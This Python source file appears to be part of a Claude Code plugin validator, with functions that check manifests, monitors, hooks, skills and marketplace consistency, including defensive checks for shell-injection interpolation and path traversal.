    """Return the ``name`` frontmatter value of a SKILL.md file, or None.

    Fail-safe by design: any read or parse error yields None so skill
    discovery never crashes on a malformed file — the skill validator is
    the surface that reports the actual defect.
    """
    try:
        content = skill_md.read_text(encoding="utf-8")
    except OSError:
        return None
    if not content.startswith("---"):
        return None
    parts = content.split("---", 2)
    if len(parts) < 3:
        return None
    try:
        frontmatter = yaml.safe_load(parts[1])
    except yaml.YAMLError:
        return None
    if isinstance(frontmatter, dict):
        name = frontmatter.get("name")
        if isinstance(name, str) and name.strip():
            return name.strip()
    return None


def _discover_plugin_skills(plugin_root: Path) -> set[str]:
    """Return the set of skill names declared by this plugin.

    GAP-10 helper (v2.22.3): scans ``<plugin>/skills/<skill>/SKILL.md`` so
    the monitors validator can cross-reference ``on-skill-invoke:<skill>``
    targets against actually-declared skills.

    CC v2.1.142: when the plugin has no ``skills/`` subdirectory, a
    root-level ``SKILL.md`` is surfaced as a skill — its invocable name is
    the ``name`` frontmatter field, so it is included here too.
    """
    skills_dir = plugin_root / "skills"
    if not skills_dir.is_dir():
        root_skill_md = plugin_root / "SKILL.md"
        if root_skill_md.is_file():
            name = _read_skill_md_name(root_skill_md)
            if name:
                return {name}
        return set()
    discovered: set[str] = set()
    for entry in skills_dir.iterdir():
        if entry.is_dir() and (entry / "SKILL.md").is_file():
            discovered.add(entry.name)
    return discovered


def _validate_monitors_array(
    entries: list[Any],
    source_label: str,
    report: ValidationReport,
    declared_skills: set[str] | None = None,
) -> None:
    """Shared per-entry validator for monitors arrays (inline or external file).

    ``declared_skills`` is the set of skill names declared by the hosting plugin.
    When supplied, ``on-skill-invoke:<name>`` targets are cross-referenced
    against the declared set; a MINOR is emitted when the referenced skill
    does not exist (GAP-10). Pass ``None`` to skip the check (e.g. when the
    caller cannot determine the plugin root).
    """
    seen: set[str] = set()
    known = {"name", "command", "description", "when"}
    for i, entry in enumerate(entries):
        if not isinstance(entry, dict):
            report.major(
                f"monitors[{i}] must be an object (plugins-reference.md:268-318)",
                source_label,
            )
            continue
        # name — required + unique
        name = entry.get("name")
        if not isinstance(name, str) or not name:
            report.major(
                f"monitors[{i}] missing required 'name' field (plugins-reference.md:302-318)",
                source_label,
            )
        elif name in seen:
            report.major(
                f"monitors[{i}] duplicate 'name' = '{name}' — monitor names must be unique",
                source_label,
            )
        else:
            seen.add(name)
        # command — required
        if not isinstance(entry.get("command"), str) or not entry.get("command"):
            report.major(
                f"monitors[{i}] missing required 'command' field (plugins-reference.md:302-318)",
                source_label,
            )
        # CC v2.1.207 — `${user_config.*}` in a monitor command is REJECTED
        # (shell-injection fix). A monitor's `command` is a SHELL-FORM string and
        # the monitor schema has NO exec-form companion (its only fields are
        # name/command/description/when — see `known` above), so EVERY occurrence
        # of the token here is the rejected shape; unlike a hook, there is no legal
        # form to spare and therefore no discriminator to apply. The changelog's
        # fix for a monitor is to read the value INSIDE the script (from a config
        # file, or from the $CLAUDE_PLUGIN_OPTION_<KEY> env var). CRITICAL because
        # Claude Code now refuses to run the monitor at all: it is broken as well
        # as unsafe (a config value carrying shell metacharacters would otherwise
        # be executed as code by the shell that parses the command string).
        monitor_tokens = find_user_config_interpolations(entry.get("command"))
        if monitor_tokens:
            report.critical(
                user_config_shell_finding("monitor", monitor_tokens, f"monitors[{i}].command"),
                source_label,
            )
        # CC v2.1.281 warns when a shell-form command leaves ${CLAUDE_PLUGIN_ROOT}
        # unquoted: the substituted path is word-split, so the monitor breaks on a
        # plugin path with a space. A monitor command is always shell form (no
        # exec-form companion). WARNING — CC itself only warns.
        if unquoted_plugin_root_in_shell(entry.get("command")):
            report.warning(
                f"monitors[{i}].command uses ${{CLAUDE_PLUGIN_ROOT}} unquoted — it breaks on plugin "
                "paths with spaces (CC v2.1.281 `claude plugin validate` warns on this). Quote it: "
                '"${CLAUDE_PLUGIN_ROOT}/script.sh".',
                source_label,
            )
        # description — required
        if not isinstance(entry.get("description"), str) or not entry.get("description"):
            report.major(
                f"monitors[{i}] missing required 'description' field (plugins-reference.md:302-318)",
                source_label,
            )
        # when — optional; must match "always" or "on-skill-invoke:<name>"
        if "when" in entry:
            when_val = entry["when"]
            if not isinstance(when_val, str) or not _MONITOR_WHEN_RE.match(when_val):
                report.major(
                    f"monitors[{i}].when = {when_val!r} must match 'always' or "
                    "'on-skill-invoke:<skill-name>' (plugins-reference.md:302-318)",
                    source_label,
                )
            elif declared_skills is not None and isinstance(when_val, str) and when_val.startswith("on-skill-invoke:"):
                # GAP-10 (v2.22.3): cross-reference the skill name against
                # declared skills. Empty declared_skills means the plugin
                # has no skills/ directory at all — still report so authors
                # notice the dangling reference.
                target = when_val.split(":", 1)[1]
                if target and target not in declared_skills:
                    report.minor(
                        f"monitors[{i}].when references unknown skill "
                        f"'{target}' — no skills/{target}/SKILL.md found "
                        "(plugins-reference.md:314)",
                        source_label,
                    )
        # unknown keys — MINOR
        if isinstance(entry, dict):
            for extra in set(entry.keys()) - known:
                report.minor(
                    f"monitors[{i}].{extra} is not a recognized monitor field "
                    "(recognized: name, command, description, when)",
                    source_label,
                )


def validate_inline_hooks(
    manifest: dict[str, Any], report: ValidationReport, plugin_root: Path | None = None
) -> None:
    """Hooks declared INLINE in plugin.json get the same checks as hooks/hooks.json.

    Claude Code loads an inline ``"hooks": {...}`` object exactly like the sidecar
    file (plugins-reference.md: "hooks/hooks.json in plugin root, or inline in
    plugin.json"). Before CC 2.1.281 sync, CPV ran ONLY the v2.1.207
    ``${user_config.*}`` shell-injection rule on the inline form, so every other
    per-hook check — event tiers, the CC 2.1.280 PermissionRequest agent-hook
    MAJOR, the unquoted ${CLAUDE_PLUGIN_ROOT} WARNING, script checks — silently
    skipped it (reproduced through the real validator). Routing the object through
    ``validate_hooks_data`` (the validate_hook SSOT) closes that hole without
    copying a single check, and still covers the v2.1.207 rule, which lives in
    ``validate_command_hook``. A malformed inline shape now fails the same
    top-level structure checks hooks.json does instead of going unexamined.

    TRDD-NS1XJNPH item 4: a STRING or string-LIST value is a PATH to a hooks
    file (the same non-default-path shape ``hooks/hooks.json`` covers) —
    previously returned unvalidated. A path that resolves inside plugin_root
    AND exists is run through the real ``validate_hooks``; a missing or
    escaping path gets the manifest path-field MAJOR shape (CC v2.1.283
    hard-fails a manifest path whose target is missing or outside the plugin
    directory). Non-str/list junk keeps its current (no-op) behavior — the
    generic manifest unknown-field warning already covers exotic shapes.
    """
    hooks_value = manifest.get("hooks")
    if isinstance(hooks_value, dict):
        # Accept both the full hooks.json document shape ({"hooks": {...}}) and
        # the bare event map the manifest usually carries ({"PreToolUse": [...]}).
        data = hooks_value if isinstance(hooks_value.get("hooks"), dict) else {"hooks": hooks_value}
        manifest_label = ".claude-plugin/plugin.json"
        hook_report = validate_hooks_data(data, plugin_root, HookValidationReport(hook_path=manifest_label))
        for result in hook_report.results:
            report.add(result.level, f"(inline hooks) {result.message}", manifest_label, result.line)
        return
    # Path-reference forms: string, or list of strings.
    if isinstance(hooks_value, str):
        path_tokens: list[str] = [hooks_value]
    elif isinstance(hooks_value, list) and hooks_value and all(isinstance(v, str) for v in hooks_value):
        path_tokens = list(hooks_value)
    else:
        # Non-str/list junk keeps current behavior (unvalidated here).
        return
    if plugin_root is None:
        return
    for token in path_tokens:
        _validate_hooks_path_token(token, plugin_root, report)


def _validate_hooks_path_token(token: str, plugin_root: Path, report: ValidationReport) -> None:
    """Validate one non-default hooks path from the manifest (TRDD-NS1XJNPH item 4).

    Security + correctness gate BEFORE any content validation: the path must
    resolve INSIDE plugin_root (no ``..`` escape) and must exist on disk. An
    escaping or missing path is a MAJOR matching the manifest path-field
    messages and is never read or linted; only a resolved, existing file gets
    the real ``validate_hooks`` run (a planted bad hook inside it produces its
    usual findings).
    """
    manifest_label = ".claude-plugin/plugin.json"
    rel = token[2:] if token.startswith("./") else token
    candidate = (plugin_root / rel).resolve()
    try:
        candidate.relative_to(plugin_root.resolve())
    except ValueError:
        report.major(
            f"Field 'hooks' contains path-traversal segment: {token} — paths "
            "escaping the plugin root do not resolve post-install "
            "(plugins-reference.md:568-571)",
            manifest_label,
        )
        return
    if not candidate.is_file():
        report.major(
            f"Field 'hooks' path does not exist: {token} — CC v2.1.283 "
            "`claude plugin validate` rejects a manifest path whose target is "
            "missing (plugins-reference.md:568-571)",
            manifest_label,
        )
        return
    hooks_report = validate_hook_file(candidate, plugin_root)
    for result in hooks_report.results:
        report.add(result.level, f"(inline hooks path '{token}') {result.message}", manifest_label, result.line)


def _collect_strings(node: Any) -> list[str]:
    """Every string value (dict values and list items, recursively) under ``node``."""
    if isinstance(node, str):
        return [node]
    if isinstance(node, dict):
        return [s for v in node.values() for s in _collect_strings(v)]
    if isinstance(node, list):
        return [s for v in node for s in _collect_strings(v)]
    return []


# Config surfaces whose values Claude Code substitutes ${user_config.*} into.
# Markdown is deliberately NOT scanned: skill/agent prose legitimately SHOWS the
# syntax (CPV's own references do), so reading it would flag documentation.
_USER_CONFIG_REF_SURFACES = ("mcpServers", "lspServers", "hooks", "monitors")
_USER_CONFIG_DEFAULT_FILES = (".mcp.json", ".lsp.json", "hooks/hooks.json", "monitors/monitors.json")


def validate_undeclared_user_config_refs(manifest: dict[str, Any], plugin_root: Path, report: ValidationReport) -> None:
    """WARN on a ``${user_config.X}`` whose ``X`` is not declared in ``userConfig``.

    CC v2.1.281's `claude plugin validate` reports undeclared references. No doc
    sentence says the plugin or server fails to load because of one, so this is
    a WARNING, not a publish gate (the v2.154.1 ruling: never invent a gate CC
    does not have). Declared keys include every channel's own ``userConfig``.
    """
    declared: set[str] = set()
    uc = manifest.get("userConfig")
    if isinstance(uc, dict):
        declared.update(k for k in uc if isinstance(k, str))
    channels = manifest.get("channels")
    if isinstance(channels, list):
        for ch in channels:
            if isinstance(ch, dict) and isinstance(ch.get("userConfig"), dict):
                declared.update(k for k in ch["userConfig"] if isinstance(k, str))

    # (source label, parsed JSON) for every config surface.
    sources: list[tuple[str, Any]] = []
    files: set[str] = set(_USER_CONFIG_DEFAULT_FILES)
    for key in _USER_CONFIG_REF_SURFACES:
        value = manifest.get(key)
        if isinstance(value, (dict, list)) and not (isinstance(value, list) and all(isinstance(v, str) for v in value)):
            sources.append((f".claude-plugin/plugin.json:{key}", value))
        # String / string-array values are PATHS to config files.
        for path in [value] if isinstance(value, str) else value if isinstance(value, list) else []:
            if isinstance(path, str) and path.endswith(".json") and not path_has_traversal(path):
                files.add(path[2:] if path.startswith("./") else path)
    for rel in sorted(files):
        fp = plugin_root / rel
        if fp.is_file():
            try:
                sources.append((rel, json.loads(fp.read_text(encoding="utf-8"))))
            except (json.JSONDecodeError, OSError, UnicodeDecodeError):
                continue  # parse errors are reported by the surface's own validator

    for label, data in sources:
        for text in _collect_strings(data):
            for token in find_user_config_interpolations(text):
                # `${user_config.KEY}` → KEY (drop any `:-default` style suffix).
                name = token[len("${user_config.") : -1].split(":", 1)[0].strip()
                if name and name not in declared:
                    report.warning(
                        f"'{token}' references user option '{name}', which is not declared in "
                        "plugin.json 'userConfig' (CC v2.1.281 `claude plugin validate` reports this)",
                        label,
                    )


def validate_monitors_entries(manifest: dict[str, Any], plugin_root: Path, report: ValidationReport) -> None:
    """Validate the ``monitors`` entries per plugins-reference.md:268-318.

    ``monitors`` may be inline in plugin.json OR a path string pointing at a
    ``monitors.json`` file. Either shape is an array of dicts requiring
    ``name`` (unique), ``command``, and ``description``. Optional ``when``
    must match the ``always``/``on-skill-invoke:<name>`` grammar.
    """
    if "monitors" not in manifest:
        return
    monitors = manifest["monitors"]
    declared_skills = _discover_plugin_skills(plugin_root)
    if isinstance(monitors, list):
        _validate_monitors_array(monitors, ".claude-plugin/plugin.json", report, declared_skills)
        return
    if isinstance(monitors, str):
        # Path string — resolve relative to plugin_root and load.
        # Strip ONLY the literal "./" prefix (same dotfile-mangling trap as
        # `_mcp_server_keys`): `lstrip("./")` would turn a `./.monitors.json`
        # dotfile reference into `monitors.json`, so `is_file()` fails and the
        # monitors-file contents are silently skipped (a monitor missing
        # `command`/`description` would pass). The `[2:]` slice preserves the
        # leading dot.
        rel = monitors[2:] if monitors.startswith("./") else monitors
        monitors_path = (plugin_root / rel).resolve()
        if not monitors_path.is_file():
            # Missing file is already flagged elsewhere (path validator);
            # we only check contents when the file actually exists.
            return
        try:
            data = json.loads(monitors_path.read_text(encoding="utf-8"))
        except (json.JSONDecodeError, OSError) as err:
            report.major(f"monitors file could not be parsed: {err}", monitors)
            return
        # monitors.json can be an array or {monitors: [...]} wrapper.
        if isinstance(data, list):
            _validate_monitors_array(data, monitors, report, declared_skills)
        elif isinstance(data, dict) and isinstance(data.get("monitors"), list):
            _validate_monitors_array(data["monitors"], monitors, report, declared_skills)
        else:
            report.major(
                f"monitors file must contain an array or {{'monitors': [...]}} wrapper, got {type(data).__name__}",
                monitors,
            )
        return
    report.major(
        f"'monitors' must be an array or path string, got {type(monitors).__name__} (plugins-reference.md:268-318)",
        ".claude-plugin/plugin.json",
    )


def validate_layout_c_consistency(
    plugin_root: Path,
    report: ValidationReport,
) -> None:
    """Validate Layout C (marketplace-in-plugin) cross-consistency.

    Layout C exists when ONE root holds BOTH `.claude-plugin/plugin.json`
    AND `.claude-plugin/marketplace.json`. The marketplace must list the
    plugin's own name (self-reference) and version must match across the
    two manifests.

    Per references/marketplace-layouts.md§"Layout C", the rules are:
      1. plugin.json.name MUST appear in marketplace.json.plugins[].name
      2. The self-referenced plugin entry MUST use source: "./" (relative).
      3. plugin.json.version MUST equal marketplace.json.plugins[<self>].version
         (when both are set).

    Severities are MAJOR for hard mismatches (would break install) and
    MINOR for soft drift (cosmetic / future-confusion).
    """
    plugin_path = plugin_root / ".claude-plugin" / "plugin.json"
    market_path = plugin_root / ".claude-plugin" / "marketplace.json"
    if not plugin_path.is_file() or not market_path.is_file():
        return  # Not Layout C — single-manifest plugins are unaffected.

    try:
        plugin_obj = json.loads(plugin_path.read_text(encoding="utf-8"))
        market_obj = json.loads(market_path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return  # Per-manifest validators already report parse errors.

    plugin_name = plugin_obj.get("name") if isinstance(plugin_obj, dict) else None
    plugin_version = plugin_obj.get("version") if isinstance(plugin_obj, dict) else None
    if not plugin_name:
        return  # Per-manifest validator already flagged missing name.

    plugins_arr = market_obj.get("plugins") if isinstance(market_obj, dict) else None
    if not isinstance(plugins_arr, list):
        return

    self_entry = None
    for entry in plugins_arr:
        if isinstance(entry, dict) and entry.get("name") == plugin_name:
            self_entry = entry
            break

    if self_entry is None:
        report.major(
            f"Layout C: plugin.json declares name='{plugin_name}' but "
            f"marketplace.json's plugins[] does not list a self-reference "
            f"with that name. Add `{{name: '{plugin_name}', source: './'}}` "
            f"to marketplace.json's plugins array, or remove marketplace.json "
            f"if this is meant to be a plain plugin.",
            ".claude-plugin/marketplace.json",
        )
        return

    # Rule 2 — source must be "./" (relative)
    src = self_entry.get("source")
    src_ok = src == "./" or src == "." or (isinstance(src, str) and src.strip() in ("./", "."))
    if not src_ok:
        report.major(
            f"Layout C: marketplace.json's self-reference for plugin "
            f"'{plugin_name}' has source={src!r}; must be './' (relative) "
            f"so install resolves to the same repo. Other source types "
            f"would re-clone the repository.",
            ".claude-plugin/marketplace.json",
        )

    # Rule 3 — version consistency
    self_version = self_entry.get("version")
    if plugin_version and self_version and plugin_version != self_version:
        report.minor(
            f"Layout C: plugin.json version '{plugin_version}' differs from "
            f"marketplace.json plugins[{plugin_name}].version '{self_version}'. "
            f"Bump both together to keep installation metadata consistent.",
            ".claude-plugin/marketplace.json",
        )

    # v2.81.0 (TRDD-c0ee9543, Phase B / GAP-13) — also use the shared
    # diff helper so description / author / keywords / homepage drift
    # between the two manifests surfaces. The helper emits NIT for
    # those fields (cosmetic), MAJOR for name (already covered above
    # by the self-entry-presence check), MINOR for version (already
    # covered above by Rule 3 — the helper will not double-report
    # because we short-circuit via opt-out logic below).
    try:
        from cpv_upstream_plugin_json import (
            diff_marketplace_vs_upstream,  # noqa: PLC0415
        )
    except ImportError:
        return  # Module not available — pre-Phase-B install; nothing to add.

    # Don't double-emit NAME-MISMATCH or VERSION-DRIFT — those map to
    # the rules above. We only forward metadata drift findings.
    drifts = diff_marketplace_vs_upstream(self_entry, plugin_obj if isinstance(plugin_obj, dict) else {})
    for drift in drifts:
        if drift.code == "RC-MKPL-METADATA-DRIFT":
            report.nit(drift.message, ".claude-plugin/marketplace.json")


def validate_manifest(
    plugin_root: Path,
    report: ValidationReport,
    marketplace_only: bool = False,
    hosting_marketplace: dict[str, Any] | None = None,
) -> dict[str, Any] | None:
    """Validate plugin.json manifest.

    Args:
        plugin_root: Path to the plugin directory
        report: ValidationReport to add results to
        marketplace_only: If True, skip plugin.json requirement
        hosting_marketplace: Parsed ``marketplace.json`` of the hosting
            marketplace (TRDD-20108ab7). Used to check cross-marketplace
            dependencies against the marketplace's
            ``allowedDependencyMarketplaces`` allowlist. ``None`` skips the
            cross-marketplace allowlist check (INFO emitted per cross-dep).

    Returns:
        The manifest dict if valid, None otherwise
    """
    manifest_path = plugin_root / ".claude-plugin" / "plugin.json"

    if not manifest_path.exists():
        if marketplace_only:
            msg = "plugin.json correctly absent (marketplace-only, strict=false)"
            report.passed(msg, ".claude-plugin/plugin.json")
            return None
        # GAP-27 (v2.22.3): plugin.json is OPTIONAL when components exist in default
        # directories per plugins-reference.md:374-385 — "If you include a manifest,
        # `name` is the only required field." Downgrade CRITICAL→MINOR when ANY of
        # the auto-discovered default directories has content. A plugin with
        # only commands/ is perfectly valid and the plugin name is derived from
        # the directory name per plugins-reference.md:341.
        default_component_dirs = (
            "commands",
            "skills",
            "agents",
            "hooks",
            "rules",
            "monitors",
            "output-styles",
        )
        has_components = any(
            (plugin_root / d).is_dir() and any((plugin_root / d).iterdir()) for d in default_component_dirs
        )
        if has_components:
            report.minor(
                "plugin.json not found — plugin is valid because components exist in "
                "default directories, but adding a manifest is recommended for "
                "discoverability and version control (plugins-reference.md:374-385)",
                ".claude-plugin/plugin.json",
            )
            return None
        report.critical(
            "plugin.json not found and no components in default directories "
            "(commands/, skills/, agents/, hooks/, rules/, monitors/, output-styles/)",
            ".claude-plugin/plugin.json",
        )
        return None

    if marketplace_only:
        report.major(
            "plugin.json EXISTS but should NOT for marketplace-only (strict=false). Remove .claude-plugin/plugin.json to fix CLI uninstall issues.",
            ".claude-plugin/plugin.json",
        )
        return None

    try:
        manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    except json.JSONDecodeError as e:
        report.critical(f"Invalid JSON in plugin.json: {e}", ".claude-plugin/plugin.json")
        return None

    report.passed("plugin.json is valid JSON", ".claude-plugin/plugin.json")

    # Fail-loud deprecation (TRDD-021250b5): the cpv.* size-override keys
    # (max_chars / max_lines / skill_size_severity) were removed — skill size
    # limits are now token-based and non-negotiable. Emit the WARNING ONCE here,
    # at the plugin level, where plugin.json is read a single time. (It used to
    # live in the per-skill token-budget check, which made validate_plugin fire
    # one identical warning per skill — 44× on CPV itself.)
    # Task G (issue #237, owner policy "in no case an user should be able to
    # customize the validation rules"): one WARNING per inert cpv.* key the
    # plugin still declares (exclude_paths, allow_root_dirs, ...). Called ONCE
    # per run here, where plugin.json is read a single time.
    warn_inert_cpv_keys(plugin_root, report)
    _removed_size_keys = removed_cpv_size_keys_present(load_cpv_config(plugin_root))
    if _removed_size_keys:
        report.warning(
            "plugin.json cpv." + ", cpv.".join(_removed_size_keys) + " no longer "
            "supported — skill size limits are token-based and non-negotiable "
            "(TRDD-021250b5).",
            ".claude-plugin/plugin.json",
        )

    # Required field: name (per Anthropic docs, ONLY 'name' is required)
    if "name" not in manifest:
        report.critical(
            "Missing required field 'name' in plugin.json",
            ".claude-plugin/plugin.json",
        )
    else:
        report.passed("Required field 'name' present", ".claude-plugin/plugin.json")

    # Recommended fields
    recommended_fields = ["version", "description"]
    for fld in recommended_fields:
        if fld not in manifest:
            report.minor(
                f"Missing recommended field '{fld}' in plugin.json",
                ".claude-plugin/plugin.json",
            )
        else:
            report.passed(
                f"Recommended field '{fld}' present",
                ".claude-plugin/plugin.json",
            )

    # Name validation — uses shared validate_component_name for uniform rules
    if "name" in manifest:
        name = manifest["name"]
        if isinstance(name, str):
            validate_component_name(name, "plugin", report)

    # Version validation — guard against non-string values (e.g. "version": 123)
    if "version" in manifest:
        version = manifest["version"]
        if not isinstance(version, str):
            report.major(
                f"Version must be a string, got {type(version).__name__}: {version}",
                ".claude-plugin/plugin.json",
            )
        elif not _PLUGIN_VERSION_RE.match(version):
            report.major(
                f"Version must be semver format (MAJOR.MINOR.PATCH, optional "
                f"-prerelease / +build, no leading zeros, no trailing garbage): {version}",
                ".claude-plugin/plugin.json",
            )

    # Check for unknown fields — warn but don't block, as custom fields
    # may be consumed by plugin scripts or external tooling.
    # Aligned with plugins-reference.md (v2.1.121).
    known_fields = {
        "name",
        "$schema",  # v2.1.120 — JSON-Schema link, ignored at load time
        "version",
        "description",
        "author",
        "homepage",
        "repository",
        "license",
        "keywords",
        "displayName",  # v2.1.143 — human-readable name shown in the /plugin picker; falls back to `name` when omitted, not used for namespacing
        "commands",
        "agents",
        "skills",
        "hooks",
        "mcpServers",
        "outputStyles",
        "themes",  # v2.1.118 — plugin-shipped theme JSON files under themes/
        "lspServers",
        "monitors",  # v2.1.105 — background monitor configs (monitors/monitors.json by default)
        "userConfig",  # User-configurable values prompted at enable time (v2.1.80)
        "channels",  # Channel declarations for message injection (v2.1.85)
        "dependencies",  # v2.1.110+ — plugin dependency declarations with semver ranges (see plugin-dependencies.md)
        "defaultEnabled",  # v2.1.154 — when false, plugin ships disabled; enable via /plugin or `claude plugin enable`
        # CPV-managed config block (TRDD-793ac32a strip-dev-parts). The
        # generator emits a `cpv.strip` block on every fresh scaffold, and
        # `cpv strip-dev-parts` reads it later. Allowlisted so CPV's own
        # creator output validates clean. Custom keys under `cpv.*` stay
        # under the same namespace per CPV ownership.
        "cpv",
        # v2.1.129 — preferred wrapper for opt-in/experimental features.
        # `themes` and `monitors` should now be declared under `experimental: { ... }`;
        # top-level placement still works but `claude plugin validate` warns.
        "experimental",
        # plugins-reference.md:552 — free-form object for the author's own data;
        # Claude Code never reads it (drew an unknown-field WARNING before).
        "metadata",
        # plugins-reference.md:573 — custom workflows/ path, replaces the default dir.
        "workflows",
        # CC v2.1.281: `claude plugin validate` stopped reporting these listing
        # metadata keys as unknown. Changelog-named only (no doc table lists
        # them) — the v5.8.0 precedent for changelog-only fields whose omission
        # emits a finding on input CC accepts.
        "privacyPolicyUrl",
        "supportUrl",
        # plugins/manifest-reference.md:139 — root-level settings object shipped
        # with the plugin; only `agent` and `subagentStatusLine` take effect, and
        # a root-level settings.json in the plugin takes precedence. WARNING-only
        # unknown-field check — no settings-shape validation added (v2.1.284 sync).
        "settings",
        # v2.1.287 Claude Mods (plugins-manifest-reference.md:146) — path to a
        # `.d.ts` file declaring a mod's `$.state` values / `$` nouns.
        "types",
    }
    for key in manifest.keys():
        if key not in known_fields:
            report.warning(
                f"Unknown manifest field '{key}' — not part of the Claude Code plugin spec. If used by plugin scripts, consider documenting it.",
                ".claude-plugin/plugin.json",
            )

    # SECURITY (TRDD-02e1672b): the cpv.* finding-suppression opt-outs were
    # removed — a plugin must NOT be able to silence CPV findings from its own
    # config (a malicious author could self-exempt malicious content). Emit a
    # one-release deprecation WARNING for any still present; CPV ignores them.
    cpv_optout_block = manifest.get("cpv")
    if isinstance(cpv_optout_block, dict):
        for removed_key in (
            # `allow_root_dirs` / `allow_orchestrator_traversal` are warned once by
            # warn_inert_cpv_keys above (task G); listing them here too would
            # emit a second WARNING for the same key.
            "allow_unversioned_dependencies",
            "allow_pipeline_drift",
        ):
            if removed_key in cpv_optout_block:
                report.warning(
                    f"[RC-DEPRECATED-OPTOUT] `cpv.{removed_key}` in plugin.json is "
                    f"no longer honored — CPV determines findings itself; a plugin "
                    f"cannot self-exempt (TRDD-02e1672b). Remove this key.",
                    ".claude-plugin/plugin.json",
                )

    # v2.1.129 — Recommend the `experimental: { themes, monitors }` wrapper.
    # Top-level `themes` and `monitors` are still honoured but `claude plugin
    # validate` emits a warning, so CPV mirrors that as a NIT (non-blocking
    # nudge) so authors discover the new shape without breaking existing files.
    experimental = manifest.get("experimental")
    for legacy_key in ("themes", "monitors"):
        # If author already nested the key under `experimental`, don't double-warn
        # on a top-level appearance — the CC loader prefers the nested copy.
        nested = isinstance(experimental, dict) and legacy_key in experimental
        if legacy_key in manifest and not nested:
            report.nit(
                f"'{legacy_key}' should be nested under 'experimental: {{ ... }}' "
                f"per v2.1.129. Top-level still works (claude plugin validate warns).",
                ".claude-plugin/plugin.json",
            )

    # When an `experimental` block is present, validate it's an object and only
    # contains recognised opt-in keys. Unknown keys inside `experimental` are
    # WARNINGs (the wrapper is a forward-compat surface, so we don't reject).
    if "experimental" in manifest:
        if not isinstance(experimental, dict):
            report.major(
                f"'experimental' must be an object, got {type(experimental).__name__} "
                "(plugins-reference.md / changelog v2.1.129)",
                ".claude-plugin/plugin.json",
            )
        else:
            # `evals` (CC v2.1.269, plugins-reference.md:580): "Directory below the
            # plugin root that holds the plugin's eval cases" — string|array. It
            # drew an unknown-key WARNING before; shape-check it instead.
            known_experimental_keys = {"themes", "monitors", "evals"}
            if "evals" in experimental:
                evals = experimental["evals"]
                evals_list = [evals] if isinstance(evals, str) else evals
                if not isinstance(evals_list, list) or not all(isinstance(e, str) for e in evals_list):
                    report.major(
                        "'experimental.evals' must be a directory path string or an array of them",
                        ".claude-plugin/plugin.json",
                    )
                elif any(path_has_traversal(e) for e in evals_list):
                    report.major(
                        "'experimental.evals' must stay below the plugin root (contains a '..' segment)",
                        ".claude-plugin/plugin.json",
                    )
            for exp_key in experimental.keys():
                if exp_key not in known_experimental_keys:
                    report.warning(
                        f"Unknown 'experimental.{exp_key}' field — not part of the "
                        "Claude Code experimental opt-in surface (v2.1.129). "
                        f"Known keys: {sorted(known_experimental_keys)}.",
                        ".claude-plugin/plugin.json",
                    )

    # plugins-reference.md:529 — "`experimental` and `metadata`: Claude Code
    # ignores a non-object value, and `claude plugin validate` reports a warning."
    if "metadata" in manifest and not isinstance(manifest["metadata"], dict):
        report.warning(
            f"'metadata' must be an object — Claude Code ignores a {type(manifest['metadata']).__name__} value",
            ".claude-plugin/plugin.json",
        )

    # Validate repository field type — Claude Code requires a string URL, not an object
    if "repository" in manifest:
        repo_val = manifest["repository"]
        if not isinstance(repo_val, str):
            report.major(
                f'Field \'repository\' must be a string URL (e.g. "https://github.com/user/repo"), not {type(repo_val).__name__}. Claude Code rejects object format like {{"type":"git","url":"..."}}.',
                ".claude-plugin/plugin.json",
            )

    # Validate author field structure (plugins-reference.md:352 — object supports {name, email, url})
    if "author" in manifest:
        author = manifest["author"]
        if isinstance(author, str):
            report.passed("Author is a string (acceptable)", ".claude-plugin/plugin.json")
        elif isinstance(author, dict):
            if "name" not in author:
                report.major(
                    "'author' object missing required 'name' field",
                    ".claude-plugin/plugin.json",
                )
            elif not isinstance(author["name"], str):
                report.major(
                    "'author.name' must be a string",
                    ".claude-plugin/plugin.json",
                )
            else:
                report.passed("Author object has valid 'name' field", ".claude-plugin/plugin.json")
            # author.url (optional, v2.1.x — spec plugins-reference.md:352)
            if "url" in author and not isinstance(author["url"], str):
                report.major(
                    f"'author.url' must be a string, got {type(author['url']).__name__}",
                    ".claude-plugin/plugin.json",
                )
        else:
            report.major(
                f"'author' must be a string or object, got {type(author).__name__}",
                ".claude-plugin/plugin.json",
            )

    # Validate keywords field
    if "keywords" in manifest:
        kw = manifest["keywords"]
        if not isinstance(kw, list):
            report.major("'keywords' must be an array", ".claude-plugin/plugin.json")
        elif not all(isinstance(k, str) for k in kw):
            report.major("'keywords' must contain only strings", ".claude-plugin/plugin.json")
        else:
            report.passed(f"Keywords: {len(kw)} keyword(s)", ".claude-plugin/plugin.json")

    # v2.1.154 — defaultEnabled: false ships the plugin disabled (enable via
    # /plugin or `claude plugin enable`). Must be a boolean.
    if "defaultEnabled" in manifest:
        de = manifest["defaultEnabled"]
        if not isinstance(de, bool):
            report.major(
                f"'defaultEnabled' must be a boolean, got {type(de).__name__}",
                ".claude-plugin/plugin.json",
            )
        else:
            report.passed(f"defaultEnabled: {de}", ".claude-plugin/plugin.json")

    # Validate homepage and license field types
    for string_field in ("homepage", "license"):
        if string_field in manifest:
            val = manifest[string_field]
            if not isinstance(val, str):
                report.major(
                    f"'{string_field}' must be a string, got {type(val).__name__}",
                    ".claude-plugin/plugin.json",
                )

    # Validate component path fields start with ./
    # Also rejects `..` segments per plugins-reference.md:568-571 — paths escaping the
    # plugin root never resolve post-install because external files aren't copied to the cache.
    path_fields = [
        "commands",
        "agents",
        "skills",
        "hooks",
        "mcpServers",
        "outputStyles",
        "lspServers",
        "monitors",
        "workflows",  # plugins-reference.md:573 — replaces the default workflows/ dir
    ]
    for key in path_fields:
        if key in manifest:
            value = manifest[key]
            # plugins-reference.md:636/641 — every path field must start with './',
            # EXCEPT `skills`, which also accepts the bare "." (the plugin root
            # itself holding a SKILL.md; the doc's own example is `"skills": ["."]`).
            # Scoped to that field and that exact string: "." in any other path
            # field, "./" prefixes elsewhere, and '..' anywhere still MAJOR.
            # Before v2.1.221 the bare "." failed CC's own manifest validation, so
            # this widens only as far as the current spec does.
            dot_ok = key == "skills"
            if isinstance(value, str) and not value.startswith("./") and not (dot_ok and value == "."):
                report.major(
                    f"Field '{key}' path must start with './': {value}",
                    ".claude-plugin/plugin.json",
                )
            if isinstance(value, str) and path_has_traversal(value):
                report.major(
                    f"Field '{key}' contains path-traversal segment '..': {value} — "
                    "paths escaping the plugin root do not resolve post-install "
                    "(plugins-reference.md:568-571)",
                    ".claude-plugin/plugin.json",
                )
